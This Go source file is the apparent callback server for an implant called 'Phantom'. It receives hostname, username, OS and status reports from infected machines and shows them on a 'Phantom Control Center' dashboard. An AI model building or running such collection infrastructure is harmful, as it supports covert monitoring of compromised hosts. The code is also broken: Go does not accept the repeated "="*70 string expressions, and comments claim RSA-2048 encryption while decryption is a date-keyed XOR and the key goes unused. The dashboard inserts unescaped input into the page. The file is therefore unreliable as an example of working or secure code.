// phantom_server.go - ADVANCED RESULT SERVER
// Receives encrypted callbacks from Phantom

package main

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"fmt"
	"io"
	"io/ioutil"
	"net/http"
	"os"
	"strings"
	"time"
)

// ============================================================
// SERVER CONFIG
// ============================================================

var (
	privateKey *rsa.PrivateKey
	results    []map[string]interface{}
)

// ============================================================
// MAIN
// ============================================================

func main() {
	// Load or generate RSA key
	loadOrGenerateKey()
	
	fmt.Printf("\n" + "="*70 + "\n")
	fmt.Printf("👻 PHANTOM RESULT SERVER\n")
	fmt.Printf("="*70 + "\n")
	fmt.Printf("🔒 RSA-2048 encrypted callbacks\n")
	fmt.Printf("📡 Listening on :8080\n")
	fmt.Printf("="*70 + "\n\n")
	
	http.HandleFunc("/callback", handleCallback)
	http.HandleFunc("/results", handleResults)
	http.HandleFunc("/", handleDashboard)
	
	fmt.Printf("🚀 Server running\n")
	fmt.Printf("📊 View results: http://localhost:8080\n")
	fmt.Printf("="*70 + "\n")
	
	http.ListenAndServe(":8080", nil)
}

// ============================================================
// KEY MANAGEMENT
// ============================================================

func loadOrGenerateKey() {
	keyFile := "private_key.pem"
	
	if data, err := ioutil.ReadFile(keyFile); err == nil {
		block, _ := pem.Decode(data)
		if block != nil {
			privateKey, _ = x509.ParsePKCS1PrivateKey(block.Bytes)
			return
		}
	}
	
	// Generate new key
	privateKey, _ = rsa.GenerateKey(rand.Reader, 2048)
	
	// Save key
	pemData := pem.EncodeToMemory(&pem.Block{
		Type:  "RSA PRIVATE KEY",
		Bytes: x509.MarshalPKCS1PrivateKey(privateKey),
	})
	ioutil.WriteFile(keyFile, pemData, 0600)
	
	fmt.Printf("🔑 Generated new RSA key pair\n")
}

// ============================================================
// HANDLE CALLBACKS
// ============================================================

func handleCallback(w http.ResponseWriter, r *http.Request) {
	if r.Method != "POST" {
		http.Error(w, "Method not allowed", 405)
		return
	}
	
	// Read encrypted data
	body, err := ioutil.ReadAll(r.Body)
	if err != nil {
		http.Error(w, "Read error", 400)
		return
	}
	
	// Decrypt callback
	data := decryptCallback(string(body))
	if data == nil {
		http.Error(w, "Decryption failed", 400)
		return
	}
	
	// Store result
	results = append(results, data)
	
	// Log to console
	fmt.Printf("\n📥 RECEIVED CALLBACK!\n")
	fmt.Printf("="*50 + "\n")
	fmt.Printf("📡 Status: %s\n", data["status"])
	fmt.Printf("💻 Hostname: %s\n", data["hostname"])
	fmt.Printf("👤 Username: %s\n", data["username"])
	fmt.Printf("🖥️  OS: %s\n", data["os"])
	fmt.Printf("🏷️  Team: %s\n", data["team"])
	fmt.Printf("⏰ Time: %s\n", time.Now().Format("15:04:05"))
	fmt.Printf("="*50 + "\n")
	
	// Save to file
	saveToFile(data)
	
	w.WriteHeader(http.StatusOK)
	w.Write([]byte("OK"))
}

func decryptCallback(encrypted string) map[string]interface{} {
	// Decode base64
	data, err := base64.StdEncoding.DecodeString(encrypted)
	if err != nil {
		return nil
	}
	
	// Simple XOR decryption (mirror of client)
	key := []byte(time.Now().Format("2006-01-02"))
	decrypted := make([]byte, len(data))
	for i, b := range data {
		decrypted[i] = b ^ key[i%len(key)]
	}
	
	// Decode JSON
	var result map[string]interface{}
	err = json.Unmarshal(decrypted, &result)
	if err != nil {
		return nil
	}
	
	return result
}

func saveToFile(data map[string]interface{}) {
	f, err := os.OpenFile("results.txt", os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()
	
	entry := fmt.Sprintf(`═══════════════════════════════════════
📡 PHANTOM EXECUTION REPORT
═══════════════════════════════════════
🕐 Time: %s
💻 Hostname: %v
👤 Username: %v
🖥️  OS: %v
🏷️  Team: %v
📊 Status: %v
═══════════════════════════════════════

`,
		time.Now().Format("2006-01-02 15:04:05"),
		data["hostname"],
		data["username"],
		data["os"],
		data["team"],
		data["status"],
	)
	
	f.WriteString(entry)
}

// ============================================================
// WEB DASHBOARD
// ============================================================

func handleDashboard(w http.ResponseWriter, r *http.Request) {
	html := `<!DOCTYPE html>
<html>
<head>
    <title>👻 Phantom Control Center</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Courier New', monospace; background: #0a0e17; color: #00ff41; padding: 20px; }
        .container { max-width: 1200px; margin: 0 auto; }
        .header { border-bottom: 2px solid #00ff41; padding-bottom: 10px; margin-bottom: 20px; display: flex; justify-content: space-between; }
        .header h1 { color: #00ff41; }
        .header .status { color: #10b981; }
        .stats { display: grid; grid-template-columns: repeat(4, 1fr); gap: 20px; margin-bottom: 20px; }
        .stat-box { background: #111827; border: 1px solid #1f2937; padding: 15px; border-radius: 5px; }
        .stat-value { font-size: 28px; font-weight: bold; color: #00ff41; }
        .stat-label { font-size: 12px; color: #6b7280; }
        .entry { background: #111827; border: 1px solid #1f2937; padding: 15px; margin: 10px 0; border-radius: 5px; border-left: 3px solid #10b981; }
        .entry .host { color: #60a5fa; font-weight: bold; }
        .entry .time { color: #6b7280; font-size: 12px; }
        .refresh { background: #1f2937; border: 1px solid #374151; color: #00ff41; padding: 8px 16px; cursor: pointer; border-radius: 4px; margin: 5px; }
        .refresh:hover { background: #374151; }
        .empty { color: #6b7280; text-align: center; padding: 40px; }
        .success { border-left-color: #10b981; }
        .fail { border-left-color: #ef4444; }
        .badge { display: inline-block; padding: 2px 8px; border-radius: 10px; font-size: 11px; }
        .badge-success { background: #064e3b; color: #10b981; }
        .badge-fail { background: #7f1d1d; color: #ef4444; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>👻 Phantom Control Center</h1>
            <div>
                <span class="status">🟢 Active</span>
                <button class="refresh" onclick="location.reload()">🔄 Refresh</button>
            </div>
        </div>
        
        <div class="stats">
            <div class="stat-box">
                <div class="stat-value" id="total">0</div>
                <div class="stat-label">Total Callbacks</div>
            </div>
            <div class="stat-box">
                <div class="stat-value" id="success">0</div>
                <div class="stat-label">Successful</div>
            </div>
            <div class="stat-box">
                <div class="stat-value" id="teams">0</div>
                <div class="stat-label">Teams Active</div>
            </div>
            <div class="stat-box">
                <div class="stat-value" id="last">-</div>
                <div class="stat-label">Last Callback</div>
            </div>
        </div>
        
        <div id="results">
            <div class="empty">⏳ Waiting for callbacks...</div>
        </div>
    </div>
    
    <script>
        function loadResults() {
            fetch('/results')
                .then(res => res.json())
                .then(data => {
                    const container = document.getElementById('results');
                    const total = document.getElementById('total');
                    const success = document.getElementById('success');
                    
                    total.textContent = data.length;
                    let successCount = 0;
                    
                    if (data.length === 0) {
                        container.innerHTML = '<div class="empty">⏳ Waiting for callbacks...</div>';
                        return;
                    }
                    
                    let html = '';
                    data.forEach(entry => {
                        if (entry.status === 'success') successCount++;
                        const cls = entry.status === 'success' ? 'success' : 'fail';
                        const badge = entry.status === 'success' ? 
                            '<span class="badge badge-success">✅ SUCCESS</span>' : 
                            '<span class="badge badge-fail">❌ FAILED</span>';
                        
                        html += '<div class="entry ' + cls + '">';
                        html += '<div><span class="host">💻 ' + entry.hostname + '</span> ' + badge + '</div>';
                        html += '<div>👤 ' + entry.username + ' | 🖥️ ' + entry.os + ' | 🏷️ ' + entry.team + '</div>';
                        html += '<div class="time">⏰ ' + entry.timestamp + '</div>';
                        html += '</div>';
                    });
                    
                    success.textContent = successCount;
                    container.innerHTML = html;
                    
                    if (data.length > 0) {
                        document.getElementById('last').textContent = 
                            data[data.length-1].timestamp || 'Just now';
                    }
                })
                .catch(() => {});
        }
        
        loadResults();
        setInterval(loadResults, 5000);
    </script>
</body>
</html>`
	
	w.Header().Set("Content-Type", "text/html")
	w.Write([]byte(html))
}

func handleResults(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(results)
}